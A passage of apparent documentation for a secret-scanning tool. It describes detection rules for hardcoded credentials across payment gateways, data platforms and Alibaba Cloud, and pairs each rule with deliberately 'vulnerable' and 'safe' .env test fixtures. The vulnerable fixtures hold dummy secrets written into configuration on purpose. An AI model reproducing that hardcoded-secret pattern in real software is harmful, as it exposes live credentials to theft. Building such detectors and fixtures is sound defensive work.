SQUARE_SANDBOX_APP_ID=sandbox-sq0idb-PublicSandboxAppId123
SQUARE_LOCATION_ID=L0CATION123456
SQUARE_ACCESS_TOKEN=<SQUARE_ACCESS_TOKEN>
ADYEN_CLIENT_KEY=pub_v2_8116000000000000000000000000
ADYEN_API_KEY=${ADYEN_API_KEY}
CASHFREE_APP_ID=CF123456789PUBLICAPPID
CASHFREE_PAYMENT_SESSION_ID=session_public_demo_9988776655
CASHFREE_SECRET_KEY=placeholder_cashfree_secret
```

### SEC_DATA_ELASTICSEARCH_KEY

**Elasticsearch API Key**

Flags Elasticsearch `Authorization: ApiKey` headers, Base64 API keys, and Elastic cluster credential assignments.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python, Shell
- **Disable:** `disabledRules: ["SEC_DATA_ELASTICSEARCH_KEY"]` (family flag: `dataPlatformRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/data-platforms.vulnerable.env`](../src/lib/rules/fixtures/data-platforms.vulnerable.env)):

```dotenv
DATABRICKS_TOKEN=dbx_workspace_token_prod_99887766aabb
SNOWFLAKE_URL=snowflake://etl_svc:SnowflakeProdPass9988!@acme-org.snowflakecomputing.com/analytics
ELASTICSEARCH_API_KEY=elastic_prod_bulk_read_key_9988776655
KAFKA_SASL_USERNAME=svc-orders-producer
KAFKA_SASL_PASSWORD=KafkaSaslBrokerPass998877!
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=atlas-priv-99887766-5544-3322-1100-aabbccddeeff
PLANETSCALE_SERVICE_TOKEN=pscale_prod_token_secret_9988776655
SUPABASE_SERVICE_ROLE_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoic2VydmljZV9yb2xlIiwiaWF0IjoxNzAwMDAwMDAwfQ.DemoServiceRoleSignature99887766
```

**Safe example** ([`src/lib/rules/fixtures/data-platforms.safe.env`](../src/lib/rules/fixtures/data-platforms.safe.env)):

```dotenv
DATABRICKS_HOST=https://adb-1234567890.1.azuredatabricks.net
DATABRICKS_TOKEN=${DATABRICKS_TOKEN}
SNOWFLAKE_URL=snowflake://etl_svc@acme-org.snowflakecomputing.com/analytics?authenticator=externalbrowser
SNOWFLAKE_PASSWORD=${SNOWFLAKE_PASSWORD}
ELASTICSEARCH_URL=https://search.internal.example:9200
ELASTICSEARCH_API_KEY=placeholder_elastic_api_key
KAFKA_SECURITY_PROTOCOL=SASL_SSL
KAFKA_SASL_MECHANISM=OAUTHBEARER
KAFKA_SASL_USERNAME=svc-orders-producer
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=your_atlas_private_key_here
PLANETSCALE_ORG=acme-analytics
DATABASE_URL=mysql://${DB_USER}:${DB_PASS}@aws.connect.psdb.cloud/app?sslaccept=strict
SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
NEXT_PUBLIC_SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
SUPABASE_PUBLISHABLE_KEY=sb_publishable_demo_public_key_1234567890
```

### SEC_PAY_PLAID_SECRET

**Plaid API Secret or Access Token**

Detects Plaid production secrets/tokens (CRITICAL) and sandbox secrets/tokens (LOW) while ignoring `PLAID_CLIENT_ID` and public `link-*` tokens.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_PAY_PLAID_SECRET"]` (family flag: `paymentGatewayRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/payment-gateways.vulnerable.env`](../src/lib/rules/fixtures/payment-gateways.vulnerable.env)):

```dotenv
RAZORPAY_KEY_SECRET=rzp_prod_secret_9988776655aabb
RAZORPAY_TEST_SECRET=rzp_sandbox_secret_9988776655aabb
PAYTM_MERCHANT_KEY=paytm_live_merchant_secret_9988776655
PAYTM_SANDBOX_KEY=paytm_staging_secret_9988776655
PAYPAL_LIVE_SECRET=paypal_prod_client_secret_9988776655
PAYPAL_SANDBOX_SECRET=paypal_sandbox_secret_9988776655
PLAID_PRODUCTION_SECRET=plaid_live_api_secret_9988776655
PLAID_SANDBOX_SECRET=plaid_sandbox_api_secret_9988776655
SQUARE_PRODUCTION_TOKEN=sq_live_access_token_9988776655
SQUARE_SANDBOX_ACCESS_TOKEN=sq_sandbox_access_token_9988776655
ADYEN_LIVE_API_KEY=adyen_prod_api_key_9988776655
ADYEN_SANDBOX_API_KEY=adyen_sandbox_api_key_9988776655
CASHFREE_LIVE_SECRET=cf_live_client_secret_9988776655
CASHFREE_SANDBOX_SECRET=cf_sandbox_client_secret_9988776655
```

**Safe example** ([`src/lib/rules/fixtures/payment-gateways.safe.env`](../src/lib/rules/fixtures/payment-gateways.safe.env)):

```dotenv
RAZORPAY_KEY_ID=rzp_live_AbCdEf12345678
RAZORPAY_TEST_KEY_ID=rzp_test_AbCdEf12345678
RAZORPAY_KEY_SECRET=${RAZORPAY_KEY_SECRET}
PAYTM_MID=MERCHANT_ID_123456
PAYTM_WEBSITE=WEBSTAGING
PAYTM_MERCHANT_KEY=your_paytm_key_placeholder
PAYPAL_CLIENT_ID=AV_PublicClientId_Example_123456
PAYPAL_CLIENT_SECRET=placeholder_paypal_secret
PLAID_CLIENT_ID=5f8d9c0b1a2b3c4d5e6f7a8b
PLAID_LINK_TOKEN=link-sandbox-11111111-2222-3333-4444-555555555555
PLAID_SECRET=${PLAID_SECRET}
SQUARE_APPLICATION_ID=sq0idp-PublicAppId1234567890
SQUARE_SANDBOX_APP_ID=sandbox-sq0idb-PublicSandboxAppId123
SQUARE_LOCATION_ID=L0CATION123456
SQUARE_ACCESS_TOKEN=<SQUARE_ACCESS_TOKEN>
ADYEN_CLIENT_KEY=pub_v2_8116000000000000000000000000
ADYEN_API_KEY=${ADYEN_API_KEY}
CASHFREE_APP_ID=CF123456789PUBLICAPPID
CASHFREE_PAYMENT_SESSION_ID=session_public_demo_9988776655
CASHFREE_SECRET_KEY=placeholder_cashfree_secret
```

### SEC_DATA_KAFKA_SASL_CREDENTIALS

**Kafka SASL Username/Password Pair**

Flags hardcoded Kafka `sasl.jaas.config` credentials and paired SASL username/password configurations.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Java Properties, Environment Config, YAML, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_DATA_KAFKA_SASL_CREDENTIALS"]` (family flag: `dataPlatformRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/data-platforms.vulnerable.env`](../src/lib/rules/fixtures/data-platforms.vulnerable.env)):

```dotenv
DATABRICKS_TOKEN=dbx_workspace_token_prod_99887766aabb
SNOWFLAKE_URL=snowflake://etl_svc:SnowflakeProdPass9988!@acme-org.snowflakecomputing.com/analytics
ELASTICSEARCH_API_KEY=elastic_prod_bulk_read_key_9988776655
KAFKA_SASL_USERNAME=svc-orders-producer
KAFKA_SASL_PASSWORD=KafkaSaslBrokerPass998877!
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=atlas-priv-99887766-5544-3322-1100-aabbccddeeff
PLANETSCALE_SERVICE_TOKEN=pscale_prod_token_secret_9988776655
SUPABASE_SERVICE_ROLE_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoic2VydmljZV9yb2xlIiwiaWF0IjoxNzAwMDAwMDAwfQ.DemoServiceRoleSignature99887766
```

**Safe example** ([`src/lib/rules/fixtures/data-platforms.safe.env`](../src/lib/rules/fixtures/data-platforms.safe.env)):

```dotenv
DATABRICKS_HOST=https://adb-1234567890.1.azuredatabricks.net
DATABRICKS_TOKEN=${DATABRICKS_TOKEN}
SNOWFLAKE_URL=snowflake://etl_svc@acme-org.snowflakecomputing.com/analytics?authenticator=externalbrowser
SNOWFLAKE_PASSWORD=${SNOWFLAKE_PASSWORD}
ELASTICSEARCH_URL=https://search.internal.example:9200
ELASTICSEARCH_API_KEY=placeholder_elastic_api_key
KAFKA_SECURITY_PROTOCOL=SASL_SSL
KAFKA_SASL_MECHANISM=OAUTHBEARER
KAFKA_SASL_USERNAME=svc-orders-producer
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=your_atlas_private_key_here
PLANETSCALE_ORG=acme-analytics
DATABASE_URL=mysql://${DB_USER}:${DB_PASS}@aws.connect.psdb.cloud/app?sslaccept=strict
SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
NEXT_PUBLIC_SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
SUPABASE_PUBLISHABLE_KEY=sb_publishable_demo_public_key_1234567890
```

### SEC_PAY_SQUARE_SECRET

**Square Access Token or OAuth Secret**

Detects Square production credentials (`sq0csp-`, `EAAA...`, `CRITICAL`) and sandbox credentials (`sandbox-sq0csb-`, `LOW`) while ignoring public Application IDs.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_PAY_SQUARE_SECRET"]` (family flag: `paymentGatewayRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/payment-gateways.vulnerable.env`](../src/lib/rules/fixtures/payment-gateways.vulnerable.env)):

```dotenv
RAZORPAY_KEY_SECRET=rzp_prod_secret_9988776655aabb
RAZORPAY_TEST_SECRET=rzp_sandbox_secret_9988776655aabb
PAYTM_MERCHANT_KEY=paytm_live_merchant_secret_9988776655
PAYTM_SANDBOX_KEY=paytm_staging_secret_9988776655
PAYPAL_LIVE_SECRET=paypal_prod_client_secret_9988776655
PAYPAL_SANDBOX_SECRET=paypal_sandbox_secret_9988776655
PLAID_PRODUCTION_SECRET=plaid_live_api_secret_9988776655
PLAID_SANDBOX_SECRET=plaid_sandbox_api_secret_9988776655
SQUARE_PRODUCTION_TOKEN=sq_live_access_token_9988776655
SQUARE_SANDBOX_ACCESS_TOKEN=sq_sandbox_access_token_9988776655
ADYEN_LIVE_API_KEY=adyen_prod_api_key_9988776655
ADYEN_SANDBOX_API_KEY=adyen_sandbox_api_key_9988776655
CASHFREE_LIVE_SECRET=cf_live_client_secret_9988776655
CASHFREE_SANDBOX_SECRET=cf_sandbox_client_secret_9988776655
```

**Safe example** ([`src/lib/rules/fixtures/payment-gateways.safe.env`](../src/lib/rules/fixtures/payment-gateways.safe.env)):

```dotenv
RAZORPAY_KEY_ID=rzp_live_AbCdEf12345678
RAZORPAY_TEST_KEY_ID=rzp_test_AbCdEf12345678
RAZORPAY_KEY_SECRET=${RAZORPAY_KEY_SECRET}
PAYTM_MID=MERCHANT_ID_123456
PAYTM_WEBSITE=WEBSTAGING
PAYTM_MERCHANT_KEY=your_paytm_key_placeholder
PAYPAL_CLIENT_ID=AV_PublicClientId_Example_123456
PAYPAL_CLIENT_SECRET=placeholder_paypal_secret
PLAID_CLIENT_ID=5f8d9c0b1a2b3c4d5e6f7a8b
PLAID_LINK_TOKEN=link-sandbox-11111111-2222-3333-4444-555555555555
PLAID_SECRET=${PLAID_SECRET}
SQUARE_APPLICATION_ID=sq0idp-PublicAppId1234567890
SQUARE_SANDBOX_APP_ID=sandbox-sq0idb-PublicSandboxAppId123
SQUARE_LOCATION_ID=L0CATION123456
SQUARE_ACCESS_TOKEN=<SQUARE_ACCESS_TOKEN>
ADYEN_CLIENT_KEY=pub_v2_8116000000000000000000000000
ADYEN_API_KEY=${ADYEN_API_KEY}
CASHFREE_APP_ID=CF123456789PUBLICAPPID
CASHFREE_PAYMENT_SESSION_ID=session_public_demo_9988776655
CASHFREE_SECRET_KEY=placeholder_cashfree_secret
```

### SEC_DATA_MONGODB_ATLAS_KEY

**MongoDB Atlas Programmatic API Key**

Detects MongoDB Atlas private programmatic API keys while ignoring public keys alone.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, Shell, Terraform, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_DATA_MONGODB_ATLAS_KEY"]` (family flag: `dataPlatformRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/data-platforms.vulnerable.env`](../src/lib/rules/fixtures/data-platforms.vulnerable.env)):

```dotenv
DATABRICKS_TOKEN=dbx_workspace_token_prod_99887766aabb
SNOWFLAKE_URL=snowflake://etl_svc:SnowflakeProdPass9988!@acme-org.snowflakecomputing.com/analytics
ELASTICSEARCH_API_KEY=elastic_prod_bulk_read_key_9988776655
KAFKA_SASL_USERNAME=svc-orders-producer
KAFKA_SASL_PASSWORD=KafkaSaslBrokerPass998877!
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=atlas-priv-99887766-5544-3322-1100-aabbccddeeff
PLANETSCALE_SERVICE_TOKEN=pscale_prod_token_secret_9988776655
SUPABASE_SERVICE_ROLE_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoic2VydmljZV9yb2xlIiwiaWF0IjoxNzAwMDAwMDAwfQ.DemoServiceRoleSignature99887766
```

**Safe example** ([`src/lib/rules/fixtures/data-platforms.safe.env`](../src/lib/rules/fixtures/data-platforms.safe.env)):

```dotenv
DATABRICKS_HOST=https://adb-1234567890.1.azuredatabricks.net
DATABRICKS_TOKEN=${DATABRICKS_TOKEN}
SNOWFLAKE_URL=snowflake://etl_svc@acme-org.snowflakecomputing.com/analytics?authenticator=externalbrowser
SNOWFLAKE_PASSWORD=${SNOWFLAKE_PASSWORD}
ELASTICSEARCH_URL=https://search.internal.example:9200
ELASTICSEARCH_API_KEY=placeholder_elastic_api_key
KAFKA_SECURITY_PROTOCOL=SASL_SSL
KAFKA_SASL_MECHANISM=OAUTHBEARER
KAFKA_SASL_USERNAME=svc-orders-producer
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=your_atlas_private_key_here
PLANETSCALE_ORG=acme-analytics
DATABASE_URL=mysql://${DB_USER}:${DB_PASS}@aws.connect.psdb.cloud/app?sslaccept=strict
SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
NEXT_PUBLIC_SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
SUPABASE_PUBLISHABLE_KEY=sb_publishable_demo_public_key_1234567890
```

### SEC_PAY_ADYEN_SECRET

**Adyen API or HMAC Key**

Detects Adyen live API/HMAC keys (`AQE...`, `CRITICAL`) and test/sandbox keys (`LOW`) while ignoring public browser `ADYEN_CLIENT_KEY` values.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_PAY_ADYEN_SECRET"]` (family flag: `paymentGatewayRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/payment-gateways.vulnerable.env`](../src/lib/rules/fixtures/payment-gateways.vulnerable.env)):

```dotenv
RAZORPAY_KEY_SECRET=rzp_prod_secret_9988776655aabb
RAZORPAY_TEST_SECRET=rzp_sandbox_secret_9988776655aabb
PAYTM_MERCHANT_KEY=paytm_live_merchant_secret_9988776655
PAYTM_SANDBOX_KEY=paytm_staging_secret_9988776655
PAYPAL_LIVE_SECRET=paypal_prod_client_secret_9988776655
PAYPAL_SANDBOX_SECRET=paypal_sandbox_secret_9988776655
PLAID_PRODUCTION_SECRET=plaid_live_api_secret_9988776655
PLAID_SANDBOX_SECRET=plaid_sandbox_api_secret_9988776655
SQUARE_PRODUCTION_TOKEN=sq_live_access_token_9988776655
SQUARE_SANDBOX_ACCESS_TOKEN=sq_sandbox_access_token_9988776655
ADYEN_LIVE_API_KEY=adyen_prod_api_key_9988776655
ADYEN_SANDBOX_API_KEY=adyen_sandbox_api_key_9988776655
CASHFREE_LIVE_SECRET=cf_live_client_secret_9988776655
CASHFREE_SANDBOX_SECRET=cf_sandbox_client_secret_9988776655
```

**Safe example** ([`src/lib/rules/fixtures/payment-gateways.safe.env`](../src/lib/rules/fixtures/payment-gateways.safe.env)):

```dotenv
RAZORPAY_KEY_ID=rzp_live_AbCdEf12345678
RAZORPAY_TEST_KEY_ID=rzp_test_AbCdEf12345678
RAZORPAY_KEY_SECRET=${RAZORPAY_KEY_SECRET}
PAYTM_MID=MERCHANT_ID_123456
PAYTM_WEBSITE=WEBSTAGING
PAYTM_MERCHANT_KEY=your_paytm_key_placeholder
PAYPAL_CLIENT_ID=AV_PublicClientId_Example_123456
PAYPAL_CLIENT_SECRET=placeholder_paypal_secret
PLAID_CLIENT_ID=5f8d9c0b1a2b3c4d5e6f7a8b
PLAID_LINK_TOKEN=link-sandbox-11111111-2222-3333-4444-555555555555
PLAID_SECRET=${PLAID_SECRET}
SQUARE_APPLICATION_ID=sq0idp-PublicAppId1234567890
SQUARE_SANDBOX_APP_ID=sandbox-sq0idb-PublicSandboxAppId123
SQUARE_LOCATION_ID=L0CATION123456
SQUARE_ACCESS_TOKEN=<SQUARE_ACCESS_TOKEN>
ADYEN_CLIENT_KEY=pub_v2_8116000000000000000000000000
ADYEN_API_KEY=${ADYEN_API_KEY}
CASHFREE_APP_ID=CF123456789PUBLICAPPID
CASHFREE_PAYMENT_SESSION_ID=session_public_demo_9988776655
CASHFREE_SECRET_KEY=placeholder_cashfree_secret
```

### SEC_DATA_PLANETSCALE_TOKEN

**PlanetScale Token or Branch Password**

Detects PlanetScale service tokens (`pscale_tkn_`), branch passwords (`pscale_pw_`), OAuth tokens, and `.psdb.cloud` connection strings with passwords.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python, YAML
- **Disable:** `disabledRules: ["SEC_DATA_PLANETSCALE_TOKEN"]` (family flag: `dataPlatformRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/data-platforms.vulnerable.env`](../src/lib/rules/fixtures/data-platforms.vulnerable.env)):

```dotenv
DATABRICKS_TOKEN=dbx_workspace_token_prod_99887766aabb
SNOWFLAKE_URL=snowflake://etl_svc:SnowflakeProdPass9988!@acme-org.snowflakecomputing.com/analytics
ELASTICSEARCH_API_KEY=elastic_prod_bulk_read_key_9988776655
KAFKA_SASL_USERNAME=svc-orders-producer
KAFKA_SASL_PASSWORD=KafkaSaslBrokerPass998877!
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=atlas-priv-99887766-5544-3322-1100-aabbccddeeff
PLANETSCALE_SERVICE_TOKEN=pscale_prod_token_secret_9988776655
SUPABASE_SERVICE_ROLE_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoic2VydmljZV9yb2xlIiwiaWF0IjoxNzAwMDAwMDAwfQ.DemoServiceRoleSignature99887766
```

**Safe example** ([`src/lib/rules/fixtures/data-platforms.safe.env`](../src/lib/rules/fixtures/data-platforms.safe.env)):

```dotenv
DATABRICKS_HOST=https://adb-1234567890.1.azuredatabricks.net
DATABRICKS_TOKEN=${DATABRICKS_TOKEN}
SNOWFLAKE_URL=snowflake://etl_svc@acme-org.snowflakecomputing.com/analytics?authenticator=externalbrowser
SNOWFLAKE_PASSWORD=${SNOWFLAKE_PASSWORD}
ELASTICSEARCH_URL=https://search.internal.example:9200
ELASTICSEARCH_API_KEY=placeholder_elastic_api_key
KAFKA_SECURITY_PROTOCOL=SASL_SSL
KAFKA_SASL_MECHANISM=OAUTHBEARER
KAFKA_SASL_USERNAME=svc-orders-producer
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=your_atlas_private_key_here
PLANETSCALE_ORG=acme-analytics
DATABASE_URL=mysql://${DB_USER}:${DB_PASS}@aws.connect.psdb.cloud/app?sslaccept=strict
SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
NEXT_PUBLIC_SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
SUPABASE_PUBLISHABLE_KEY=sb_publishable_demo_public_key_1234567890
```

### SEC_PAY_CASHFREE_SECRET

**Cashfree Client Secret Key**

Detects Cashfree production client secrets (`cfsk_ma_prod_...`, `CRITICAL`) and test/sandbox secrets (`cfsk_ma_test_...`, `LOW`) while ignoring `CASHFREE_APP_ID`.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_PAY_CASHFREE_SECRET"]` (family flag: `paymentGatewayRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/payment-gateways.vulnerable.env`](../src/lib/rules/fixtures/payment-gateways.vulnerable.env)):

```dotenv
RAZORPAY_KEY_SECRET=rzp_prod_secret_9988776655aabb
RAZORPAY_TEST_SECRET=rzp_sandbox_secret_9988776655aabb
PAYTM_MERCHANT_KEY=paytm_live_merchant_secret_9988776655
PAYTM_SANDBOX_KEY=paytm_staging_secret_9988776655
PAYPAL_LIVE_SECRET=paypal_prod_client_secret_9988776655
PAYPAL_SANDBOX_SECRET=paypal_sandbox_secret_9988776655
PLAID_PRODUCTION_SECRET=plaid_live_api_secret_9988776655
PLAID_SANDBOX_SECRET=plaid_sandbox_api_secret_9988776655
SQUARE_PRODUCTION_TOKEN=sq_live_access_token_9988776655
SQUARE_SANDBOX_ACCESS_TOKEN=sq_sandbox_access_token_9988776655
ADYEN_LIVE_API_KEY=adyen_prod_api_key_9988776655
ADYEN_SANDBOX_API_KEY=adyen_sandbox_api_key_9988776655
CASHFREE_LIVE_SECRET=cf_live_client_secret_9988776655
CASHFREE_SANDBOX_SECRET=cf_sandbox_client_secret_9988776655
```

**Safe example** ([`src/lib/rules/fixtures/payment-gateways.safe.env`](../src/lib/rules/fixtures/payment-gateways.safe.env)):

```dotenv
RAZORPAY_KEY_ID=rzp_live_AbCdEf12345678
RAZORPAY_TEST_KEY_ID=rzp_test_AbCdEf12345678
RAZORPAY_KEY_SECRET=${RAZORPAY_KEY_SECRET}
PAYTM_MID=MERCHANT_ID_123456
PAYTM_WEBSITE=WEBSTAGING
PAYTM_MERCHANT_KEY=your_paytm_key_placeholder
PAYPAL_CLIENT_ID=AV_PublicClientId_Example_123456
PAYPAL_CLIENT_SECRET=placeholder_paypal_secret
PLAID_CLIENT_ID=5f8d9c0b1a2b3c4d5e6f7a8b
PLAID_LINK_TOKEN=link-sandbox-11111111-2222-3333-4444-555555555555
PLAID_SECRET=${PLAID_SECRET}
SQUARE_APPLICATION_ID=sq0idp-PublicAppId1234567890
SQUARE_SANDBOX_APP_ID=sandbox-sq0idb-PublicSandboxAppId123
SQUARE_LOCATION_ID=L0CATION123456
SQUARE_ACCESS_TOKEN=<SQUARE_ACCESS_TOKEN>
ADYEN_CLIENT_KEY=pub_v2_8116000000000000000000000000
ADYEN_API_KEY=${ADYEN_API_KEY}
CASHFREE_APP_ID=CF123456789PUBLICAPPID
CASHFREE_PAYMENT_SESSION_ID=session_public_demo_9988776655
CASHFREE_SECRET_KEY=placeholder_cashfree_secret
```

### SEC_DATA_SUPABASE_SERVICE_ROLE_JWT

**Supabase Service Role JWT**

Flags Supabase `service_role` JWTs and `sb_secret_` keys that bypass Row Level Security while ignoring public `anon` keys.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python, YAML
- **Disable:** `disabledRules: ["SEC_DATA_SUPABASE_SERVICE_ROLE_JWT"]` (family flag: `dataPlatformRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/data-platforms.vulnerable.env`](../src/lib/rules/fixtures/data-platforms.vulnerable.env)):

```dotenv
DATABRICKS_TOKEN=dbx_workspace_token_prod_99887766aabb
SNOWFLAKE_URL=snowflake://etl_svc:SnowflakeProdPass9988!@acme-org.snowflakecomputing.com/analytics
ELASTICSEARCH_API_KEY=elastic_prod_bulk_read_key_9988776655
KAFKA_SASL_USERNAME=svc-orders-producer
KAFKA_SASL_PASSWORD=KafkaSaslBrokerPass998877!
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=atlas-priv-99887766-5544-3322-1100-aabbccddeeff
PLANETSCALE_SERVICE_TOKEN=pscale_prod_token_secret_9988776655
SUPABASE_SERVICE_ROLE_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoic2VydmljZV9yb2xlIiwiaWF0IjoxNzAwMDAwMDAwfQ.DemoServiceRoleSignature99887766
```

**Safe example** ([`src/lib/rules/fixtures/data-platforms.safe.env`](../src/lib/rules/fixtures/data-platforms.safe.env)):

```dotenv
DATABRICKS_HOST=https://adb-1234567890.1.azuredatabricks.net
DATABRICKS_TOKEN=${DATABRICKS_TOKEN}
SNOWFLAKE_URL=snowflake://etl_svc@acme-org.snowflakecomputing.com/analytics?authenticator=externalbrowser
SNOWFLAKE_PASSWORD=${SNOWFLAKE_PASSWORD}
ELASTICSEARCH_URL=https://search.internal.example:9200
ELASTICSEARCH_API_KEY=placeholder_elastic_api_key
KAFKA_SECURITY_PROTOCOL=SASL_SSL
KAFKA_SASL_MECHANISM=OAUTHBEARER
KAFKA_SASL_USERNAME=svc-orders-producer
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=your_atlas_private_key_here
PLANETSCALE_ORG=acme-analytics
DATABASE_URL=mysql://${DB_USER}:${DB_PASS}@aws.connect.psdb.cloud/app?sslaccept=strict
SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
NEXT_PUBLIC_SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
SUPABASE_PUBLISHABLE_KEY=sb_publishable_demo_public_key_1234567890
```

### SEC_CLOUD_ALIBABA_ACCESS_KEY

**Alibaba Cloud AccessKey Pair**

Detects Alibaba Cloud AccessKey IDs (`LTAI...`) and contextual AccessKey secrets.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python, Terraform
- **Disable:** `disabledRules: ["SEC_CLOUD_ALIBABA_ACCESS_KEY"]` (family flag: `cloudProviderRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/cloud-providers.vulnerable.env`](../src/lib/rules/fixtures/cloud-providers.vulnerable.env)):

```dotenv
ALIBABA_CLOUD_ACCESS_KEY_ID=ali_access_key_prod_9988776655
TENCENTCLOUD_SECRET_ID=tencent_secret_id_prod_9988776655
HUAWEICLOUD_SDK_AK=HUAWEICLOUDACCESSKEY998877
OCI_SIGNING_KEY=oci_rsa_signing_key_material_9988776655
IBMCLOUD_API_KEY=ibm_cloud_iam_apikey_prod_9988776655
LINODE_TOKEN=linode_pat_prod_secret_9988776655aabbccdd
VULTR_API_KEY=VULTRPRODAPIKEYVALUE9988776655AABBCC
SCW_SECRET_KEY=99887766-5544-3322-1100-aabbccddeeff
```

